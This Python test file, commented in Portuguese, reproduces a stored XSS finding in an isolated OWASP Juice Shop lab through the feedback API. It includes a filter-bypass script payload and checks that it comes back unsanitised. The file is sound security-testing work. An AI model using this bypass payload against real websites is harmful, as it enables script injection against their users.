"""LAB-002: XSS persistente no feedback do Juice Shop, reproduzido inteiramente pela API, sem
usar o frontend. Achado documentado em lab/findings/LAB-002.md (ASVS V5.2.2, V5.2.5, V5.3.3).

Reprodução contra o container isolado (lab_net, sem saída à internet); nenhuma rede de terceiros
é tocada (FR-LAB-04).
"""

import httpx

CAPTCHA = "/rest/captcha/"
FEEDBACKS = "/api/Feedbacks"
# Payload documentado na "Pwning OWASP Juice Shop" guide (parte 2, desafio de XSS persistente),
# desenhado para contornar um filtro ingênuo que remove "<script>" de forma não recursiva.
PAYLOAD = "<<a>script>alert(`xss`)<</a>/script>"


def _solve_captcha(client: httpx.Client) -> dict[str, object]:
    """O endpoint de feedback exige um captcha matemático resolvido no próprio pedido anterior."""
    challenge = client.get(CAPTCHA).json()
    return {"captchaId": challenge["captchaId"], "captcha": challenge["answer"]}


def test_a_feedback_comment_is_stored_and_echoed_back_without_sanitization(
    client: httpx.Client,
) -> None:
    """Impacto demonstrado: o payload volta intacto em GET /api/Feedbacks, pronto para ser
    renderizado como HTML por quem lê os feedbacks (painel administrativo)."""
    submission = client.post(FEEDBACKS, json={
        "comment": PAYLOAD, "rating": 5, **_solve_captcha(client),
    })
    assert submission.status_code == 201, (
        f"esperava o feedback aceito (comportamento vulnerável conhecido); "
        f"recebi {submission.status_code}: {submission.text[:200]}"
    )
    stored_comment = submission.json()["data"]["comment"]
    assert stored_comment == PAYLOAD, "esperava o payload armazenado sem nenhuma sanitização"

    listing = client.get(FEEDBACKS)
    assert listing.status_code == 200
    comments = [row["comment"] for row in listing.json()["data"]]
    assert PAYLOAD in comments, "esperava o payload intacto na listagem pública de feedbacks"


def test_a_normal_comment_without_markup_is_accepted_and_unchanged(client: httpx.Client) -> None:
    """Controle negativo: um comentário comum continua funcionando normalmente."""
    text = "Ótimo suco de laranja, chegou rápido."
    submission = client.post(FEEDBACKS, json={
        "comment": text, "rating": 5, **_solve_captcha(client),
    })
    assert submission.status_code == 201
    assert submission.json()["data"]["comment"] == text


def test_feedback_without_a_valid_captcha_is_rejected(client: httpx.Client) -> None:
    """Controle negativo: sem captcha válido, o pedido falha (confirma que o fluxo exige um)."""
    submission = client.post(FEEDBACKS, json={"comment": PAYLOAD, "rating": 5})
    assert submission.status_code != 201
